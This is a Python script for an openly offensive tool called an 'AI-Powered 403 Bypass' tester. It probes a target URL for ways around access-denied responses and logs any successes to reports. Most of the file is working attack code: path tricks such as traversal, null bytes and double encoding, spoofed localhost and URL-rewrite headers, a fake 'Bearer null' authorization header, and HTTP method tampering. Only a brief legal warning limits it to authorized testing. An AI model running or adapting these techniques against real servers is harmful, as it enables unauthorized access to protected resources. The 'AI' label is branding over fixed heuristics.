#!/usr/bin/env python3
"""
AI-Powered 403 Bypass Professional
Smart, adaptive bypass testing with strategic intelligence
"""

import requests
import json
import time
import argparse
import sys
import os
import hashlib
import random
from datetime import datetime
from urllib.parse import urlparse, urljoin, quote
from concurrent.futures import ThreadPoolExecutor, as_completed

print("""

███╗░░██╗██╗░░░██╗██╗░░░░░██╗░░░░░██████╗░░█████╗░░█████╗░  ░█████╗░██╗░░██╗
████╗░██║██║░░░██║██║░░░░░██║░░░░░╚════██╗██╔══██╗██╔══██╗  ██╔══██╗██║░██╔╝
██╔██╗██║██║░░░██║██║░░░░░██║░░░░░░░███╔═╝██║░░██║██║░░██║  ██║░░██║█████═╝░
██║╚████║██║░░░██║██║░░░░░██║░░░░░██╔══╝░░██║░░██║██║░░██║  ██║░░██║██╔═██╗░
██║░╚███║╚██████╔╝███████╗███████╗███████╗╚█████╔╝╚█████╔╝  ╚█████╔╝██║░╚██╗
╚═╝░░╚══╝░╚═════╝░╚══════╝╚══════╝╚══════╝░╚════╝░░╚════╝░  ░╚════╝░╚═╝░░╚═╝
  AI-Bypass 403  – NULL200OK 💀🔥created by NABEEL 🔥💀


""")

class AISecurityTester:
    def __init__(self, target_url, output_dir="ai_reports"):
        self.target_url = target_url.rstrip('/')
        self.output_dir = output_dir
        os.makedirs(output_dir, exist_ok=True)
        
        parsed = urlparse(target_url)
        self.base_url = f"{parsed.scheme}://{parsed.netloc}"
        self.original_path = parsed.path if parsed.path else "/"
        
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        self.results = []
        self.successes = []
        self.technique_stats = {}
        
        # AI Knowledge Base
        self.knowledge = {
            'high_success': ['x_forwarded_for', 'path_traversal', 'method_override'],
            'server_specific': {
                'nginx': ['merge_slashes', 'case_insensitive'],
                'apache': ['htaccess_bypass', 'handler_confusion'],
                'iis': ['verb_tampering', 'shortname']
            }
        }
    
    def analyze_target(self):
        """AI-driven target analysis"""
        print("[AI] Analyzing target...")
        
        # Test original request
        initial = self.make_request(self.original_path)
        
        # Server fingerprinting
        server = initial.get('response_headers', {}).get('server', '').lower()
        server_type = 'unknown'
        for key in ['nginx', 'apache', 'iis', 'cloudflare']:
            if key in server:
                server_type = key
                break
        
        analysis = {
            'server': server_type,
            'original_status': initial.get('status_code'),
            'security_level': self.assess_security(initial),
            'recommended_approach': self.select_approach(server_type)
        }
        
        print(f"[AI] Server: {analysis['server']}")
        print(f"[AI] Security Level: {analysis['security_level']}")
        print(f"[AI] Strategy: {analysis['recommended_approach']}")
        
        return analysis
    
    def assess_security(self, response):
        """Assess target security posture"""
        score = 0
        headers = response.get('response_headers', {})
        
        if response.get('status_code') == 403:
            score += 20
        
        security_headers = ['waf', 'firewall', 'cf-ray', 'akamai']
        if any(h in str(headers).lower() for h in security_headers):
            score += 30
        
        return 'high' if score > 40 else 'medium' if score > 20 else 'low'
    
    def select_approach(self, server_type):
        """Select testing approach based on server"""
        approaches = {
            'nginx': 'path_centric',
            'apache': 'header_intensive',
            'iis': 'method_focused',
            'cloudflare': 'protocol_evasion'
        }
        return approaches.get(server_type, 'balanced')
    
    def make_request(self, path, headers=None, method="GET", data=None):
        """Make HTTP request with tracking"""
        url = urljoin(self.base_url, path.lstrip('/'))
        
        req_headers = self.session.headers.copy()
        if headers:
            req_headers.update(headers)
        
        # Add request fingerprint
        req_headers['X-AI-Request-ID'] = hashlib.md5(
            f"{datetime.now().isoformat()}{path}".encode()
        ).hexdigest()[:8]
        
        try:
            if method.upper() == "POST":
                resp = self.session.post(url, headers=req_headers, data=data, timeout=10)
            elif method.upper() == "PUT":
                resp = self.session.put(url, headers=req_headers, data=data, timeout=10)
            elif method.upper() == "DELETE":
                resp = self.session.delete(url, headers=req_headers, timeout=10)
            elif method.upper() == "HEAD":
                resp = self.session.head(url, headers=req_headers, timeout=10)
            else:
                resp = self.session.get(url, headers=req_headers, timeout=10)
            
            return {
                'url': url,
                'method': method,
                'headers': dict(req_headers),
                'status_code': resp.status_code,
                'response_headers': dict(resp.headers),
                'content_length': len(resp.content),
                'redirect': resp.history[0].url if resp.history else None
            }
        except Exception as e:
            return {
                'url': url,
                'method': method,
                'error': str(e),
                'status_code': 0
            }
    
    def execute_strategy(self, approach):
        """Execute AI-selected strategy"""
        strategies = {
            'path_centric': self.path_centric_attack,
            'header_intensive': self.header_intensive_attack,
            'method_focused': self.method_focused_attack,
            'protocol_evasion': self.protocol_evasion_attack,
            'balanced': self.balanced_attack
        }
        
        strategy_func = strategies.get(approach, self.balanced_attack)
        print(f"[AI] Executing {approach} strategy...")
        strategy_func()
    
    def path_centric_attack(self):
        """Focus on path manipulation techniques"""
        techniques = [
            ("Add trailing slash", f"{self.original_path}/"),
            ("Add double slash", f"{self.original_path}//"),
            ("URL encode", quote(self.original_path)),
            ("Add .json", f"{self.original_path}.json"),
            ("Add null byte", f"{self.original_path}%00"),
            ("Case variation", self.original_path.upper()),
            ("Add semicolon", f"{self.original_path};"),
            ("Path traversal", f"{self.original_path}/../"),
            ("Double encode", quote(quote(self.original_path))),
            ("Add tilde", f"{self.original_path}~")
        ]
        
        self.test_techniques(techniques, "path")
    
    def header_intensive_attack(self):
        """Focus on header manipulation"""
        header_sets = [
            ("IP Spoofing", {"X-Forwarded-For": "127.0.0.1", "X-Real-IP": "localhost"}),
            ("Path Override", {"X-Original-URL": "/", "X-Rewrite-URL": "/"}),
            ("Referer Spoof", {"Referer": self.base_url}),
            ("Cloudflare Bypass", {"CF-Connecting-IP": "127.0.0.1", "True-Client-IP": "localhost"}),
            ("Auth Bypass", {"Authorization": "Bearer null", "X-API-Key": "test"}),
            ("Mobile Spoof", {"User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X)"}),
            ("Cache Poison", {"X-Forwarded-Proto": "https", "X-Forwarded-SSL": "on"})
        ]
        
        for name, headers in header_sets:
            result = self.make_request(self.original_path, headers=headers)
            self.record_result(name, result, f"Headers: {list(headers.keys())}")
            time.sleep(0.1)
    
    def method_focused_attack(self):
        """Focus on HTTP method tampering"""
        methods = ['GET', 'POST', 'PUT', 'DELETE', 'PATCH', 'HEAD', 'OPTIONS', 
                  'TRACE', 'CONNECT', 'PROPFIND', 'PROPPATCH']
        
        # Add method override tests
        overrides = [
            ("X-HTTP-Method-Override", {"X-HTTP-Method-Override": "GET"}),
            ("X-HTTP-Method", {"X-HTTP-Method": "GET"}),
            ("_method param", None, {"_method": "GET"})
        ]
        
        for method in methods:
            result = self.make_request(self.original_path, method=method)
            self.record_result(f"Method: {method}", result, f"HTTP {method}")
            time.sleep(0.1)
    
    def protocol_evasion_attack(self):
        """Protocol-level evasion techniques"""
        techniques = [
            ("HTTP/1.0 headers", {"X-Forwarded-Proto": "http/1.0"}),
            ("Chunked encoding", {"Transfer-Encoding": "chunked"}),
            ("Size overflow", {"Content-Length": "1000000"}),
            ("Keep-Alive abuse", {"Connection": "keep-alive, upgrade"}),
            ("HTTP/0.9 simulation", {"X-HTTP-Version": "0.9"})
        ]
        
        for name, headers in techniques:
            result = self.make_request(self.original_path, headers=headers, method="POST")
            self.record_result(f"Protocol: {name}", result, f"Headers: {headers}")
            time.sleep(0.15)
    
    def balanced_attack(self):
        """Balanced multi-vector attack"""
        print("[AI] Executing balanced attack strategy...")
        
        # Run all strategies but limited
        self.path_centric_attack()
        time.sleep(0.5)
        self.header_intensive_attack()
        time.sleep(0.5)
        self.method_focused_attack()
    
    def test_techniques(self, techniques, category):
        """Test a list of techniques"""
        with ThreadPoolExecutor(max_workers=5) as executor:
            futures = []
            for name, technique in techniques:
                if category == "path":
                    future = executor.submit(self.make_request, technique)
                else:
                    future = executor.submit(self.make_request, self.original_path, 
                                           headers=technique if isinstance(technique, dict) else None)
                futures.append((name, technique, future))
            
            for name, tech, future in futures:
                try:
                    result = future.result(timeout=10)
                    details = f"Path: {tech}" if category == "path" else f"Tech: {tech}"
                    self.record_result(name, result, details)
                except Exception as e:
                    print(f"[ERROR] {name}: {e}")
    
    def record_result(self, technique, result, details=""):
        """Record and analyze test result"""
        record = {
            'technique': technique,
            'timestamp': datetime.now().isoformat(),
            'details': details,
            'result': result
        }
        
        self.results.append(record)
        
        # Track statistics
        if technique not in self.technique_stats:
            self.technique_stats[technique] = {'attempts': 0, 'successes': 0}
        
        self.technique_stats[technique]['attempts'] += 1
        
        status = result.get('status_code', 0)
        
        # Check for success (not just 200)
        if status == 200:
            self.technique_stats[technique]['successes'] += 1
            self.successes.append(record)
            print(f"[SUCCESS] {technique}: Status {status}")
            self.log_success(record)
        elif status not in [403, 404, 401, 400]:
            # Interesting response
            print(f"[INTERESTING] {technique}: Status {status}")
    
    def log_success(self, record):
        """Log successful bypass"""
        log_file = os.path.join(self.output_dir, "successes.log")
        with open(log_file, 'a') as f:
            f.write(f"\n{'='*60}\n")
            f.write(f"SUCCESS: {record['technique']}\n")
            f.write(f"Time: {record['timestamp']}\n")
            f.write(f"URL: {record['result']['url']}\n")
            f.write(f"Status: {record['result']['status_code']}\n")
            f.write(f"Details: {record['details']}\n")
    
    def generate_reports(self):
        """Generate comprehensive reports"""
        print("\n[AI] Generating reports...")
        
        # Generate all report types
        reports = {
            'html': self.generate_html_report(),
            'json': self.generate_json_report(),
            'txt': self.generate_txt_report()
        }
        
        # Generate AI insights
        self.generate_ai_insights()
        
        return reports
    
    def generate_html_report(self):
        """Generate HTML report"""
        html_file = os.path.join(self.output_dir, "report.html")
        
        html = f"""<!DOCTYPE html>
<html>
<head>
    <title>AI 403 Bypass Report</title>
    <style>
        body {{ font-family: Arial, sans-serif; margin: 40px; }}
        .success {{ background: #d4edda; padding: 15px; margin: 10px 0; }}
        .header {{ background: #2c3e50; color: white; padding: 20px; }}
        table {{ width: 100%; border-collapse: collapse; }}
        th, td {{ border: 1px solid #ddd; padding: 8px; }}
        th {{ background: #f2f2f2; }}
    </style>
</head>
<body>
    <div class="header">
        <h1>AI-Powered 403 Bypass Report</h1>
        <p>Target: {self.target_url}</p>
        <p>Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</p>
        <p>Tests: {len(self.results)} | Successes: {len(self.successes)}</p>
    </div>
"""
        
        if self.successes:
            html += "<h2>Successful Bypasses</h2>"
            for i, success in enumerate(self.successes, 1):
                result = success['result']
                html += f"""
                <div class="success">
                    <h3>Bypass #{i}: {success['technique']}</h3>
                    <p><strong>URL:</strong> {result['url']}</p>
                    <p><strong>Method:</strong> {result['method']}</p>
                    <p><strong>Status:</strong> {result['status_code']}</p>
                    <p><strong>Details:</strong> {success['details']}</p>
                    <h4>Request Headers:</h4>
                    <pre>{json.dumps(result.get('headers', {}), indent=2)}</pre>
                </div>
                """
        
        html += f"""
    <h2>All Test Results ({len(self.results)})</h2>
    <table>
        <tr><th>#</th><th>Technique</th><th>Status</th><th>Details</th></tr>
"""
        
        for i, test in enumerate(self.results, 1):
            status = test['result'].get('status_code', 'Error')
            color = 'green' if status == 200 else 'red' if status == 403 else 'orange'
            html += f"""
        <tr>
            <td>{i}</td>
            <td>{test['technique']}</td>
            <td style="color: {color}">{status}</td>
            <td>{test['details'][:50]}...</td>
        </tr>
"""
        
        html += """
    </table>
</body>
</html>
"""
        
        with open(html_file, 'w') as f:
            f.write(html)
        
        print(f"[+] HTML report: {html_file}")
        return html_file
    
    def generate_json_report(self):
        """Generate JSON report"""
        json_file = os.path.join(self.output_dir, "report.json")
        
        report = {
            'target': self.target_url,
            'timestamp': datetime.now().isoformat(),
            'statistics': {
                'total_tests': len(self.results),
                'successful_bypasses': len(self.successes),
                'success_rate': (len(self.successes) / len(self.results) * 100) if self.results else 0,
                'technique_effectiveness': self.technique_stats
            },
            'successful_bypasses': [
                {
                    'technique': s['technique'],
                    'details': s['details'],
                    'url': s['result']['url'],
                    'method': s['result']['method'],
                    'status': s['result']['status_code'],
                    'headers': s['result'].get('headers', {})
                }
                for s in self.successes
            ]
        }
        
        with open(json_file, 'w') as f:
            json.dump(report, f, indent=2)
        
        print(f"[+] JSON report: {json_file}")
        return json_file
    
    def generate_txt_report(self):
        """Generate text report"""
        txt_file = os.path.join(self.output_dir, "report.txt")
        
        with open(txt_file, 'w') as f:
            f.write("="*80 + "\n")
            f.write("AI 403 BYPASS REPORT\n")
            f.write("="*80 + "\n\n")
            
            f.write(f"Target: {self.target_url}\n")
            f.write(f"Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"Total Tests: {len(self.results)}\n")
            f.write(f"Successful Bypasses: {len(self.successes)}\n\n")
            
            if self.successes:
                f.write("SUCCESSFUL BYPASSES:\n")
                f.write("-"*80 + "\n")
                for i, success in enumerate(self.successes, 1):
                    result = success['result']
                    f.write(f"\n{i}. {success['technique']}\n")
                    f.write(f"   URL: {result['url']}\n")
                    f.write(f"   Method: {result['method']}\n")
                    f.write(f"   Status: {result['status_code']}\n")
                    f.write(f"   Details: {success['details']}\n")
                    f.write(f"   Request Headers:\n")
                    for h, v in result.get('headers', {}).items():
                        f.write(f"     {h}: {v}\n")
                f.write("\n" + "="*80 + "\n\n")
            
            f.write("TECHNIQUE EFFECTIVENESS:\n")
            f.write("-"*80 + "\n")
            for tech, stats in self.technique_stats.items():
                success_rate = (stats['successes'] / stats['attempts'] * 100) if stats['attempts'] > 0 else 0
                f.write(f"{tech}: {success_rate:.1f}% ({stats['successes']}/{stats['attempts']})\n")
        
        print(f"[+] Text report: {txt_file}")
        return txt_file
    
    def generate_ai_insights(self):
        """Generate AI insights report"""
        insights_file = os.path.join(self.output_dir, "ai_insights.json")
        
        insights = {
            'most_effective_techniques': sorted(
                self.technique_stats.items(),
                key=lambda x: (x[1]['successes'] / x[1]['attempts']) if x[1]['attempts'] > 0 else 0,
                reverse=True
            )[:5],
            'recommendations': self.generate_recommendations(),
            'security_assessment': self.assess_vulnerability()
        }
        
        with open(insights_file, 'w') as f:
            json.dump(insights, f, indent=2)
        
        print(f"[+] AI insights: {insights_file}")
        return insights_file
    
    def generate_recommendations(self):
        """Generate security recommendations"""
        recs = []
        
        if any('path' in s['technique'].lower() for s in self.successes):
            recs.append("Implement proper path normalization")
        
        if any('header' in s['technique'].lower() for s in self.successes):
            recs.append("Validate and sanitize all HTTP headers")
        
        if any('method' in s['technique'].lower() for s in self.successes):
            recs.append("Implement consistent access control across all HTTP methods")
        
        if len(self.successes) > 0:
            recs.append("Review and harden access control configurations")
        
        return recs
    
    def assess_vulnerability(self):
        """Assess overall vulnerability"""
        if len(self.successes) == 0:
            return {"level": "low", "description": "No bypasses found, good security"}
        elif len(self.successes) <= 2:
            return {"level": "medium", "description": "Minor configuration issues"}
        elif len(self.successes) <= 5:
            return {"level": "high", "description": "Multiple security bypasses possible"}
        else:
            return {"level": "critical", "description": "Serious access control vulnerabilities"}
    
    def run(self):
        """Main execution"""
        print(f"\n{'='*60}")
        print("AI-POWERED 403 BYPASS TESTER")
        print(f"{'='*60}")
        print(f"Target: {self.target_url}")
        print(f"Time: {datetime.now().strftime('%H:%M:%S')}")
        print(f"{'='*60}\n")
        
        start_time = time.time()
        
        # AI Analysis
        analysis = self.analyze_target()
        
        # Execute strategy
        self.execute_strategy(analysis['recommended_approach'])
        
        # If no successes with primary strategy, try balanced
        if len(self.successes) == 0 and analysis['recommended_approach'] != 'balanced':
            print("\n[AI] No successes with primary strategy, trying balanced approach...")
            self.balanced_attack()
        
        elapsed = time.time() - start_time
        
        print(f"\n{'='*60}")
        print("TESTING COMPLETE")
        print(f"{'='*60}")
        print(f"Time: {elapsed:.1f}s")
        print(f"Tests: {len(self.results)}")
        print(f"Successes: {len(self.successes)}")
        
        if self.results:
            success_rate = (len(self.successes) / len(self.results)) * 100
            print(f"Success Rate: {success_rate:.1f}%")
        
        print(f"{'='*60}\n")
        
        # Generate reports
        self.generate_reports()
        
        if self.successes:
            print(f"[+] Found {len(self.successes)} bypasses!")
            print("[+] Check the reports directory for details")
        else:
            print("[!] No bypasses found")
            print("[!] Target appears well-protected")

def main():
    parser = argparse.ArgumentParser(
        description='AI-Powered-NULL200OK 403 Bypass Tester',
        epilog='For authorized security testing only!'
    )
    
    parser.add_argument('url', help='Target URL (e.g., https://example.com/admin)')
    parser.add_argument('-o', '--output', default='ai_reports', 
                       help='Output directory (default: ai_reports)')
    parser.add_argument('-t', '--threads', type=int, default=5,
                       help='Threads for concurrent testing (default: 5)')
    parser.add_argument('-d', '--delay', type=float, default=0.1,
                       help='Delay between requests (default: 0.1s)')
    
    args = parser.parse_args()
    
    print("⚠️ NULL200OK  LEGAL WARNING: For authorized testing only!")
    print("   Unauthorized use is illegal and unethical.\n")
    
    try:
        tester = AISecurityTester(args.url, args.output)
        tester.run()
    except KeyboardInterrupt:
        print("\n[!] Testing interrupted")
        sys.exit(1)
    except Exception as e:
        print(f"[!] Error: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()
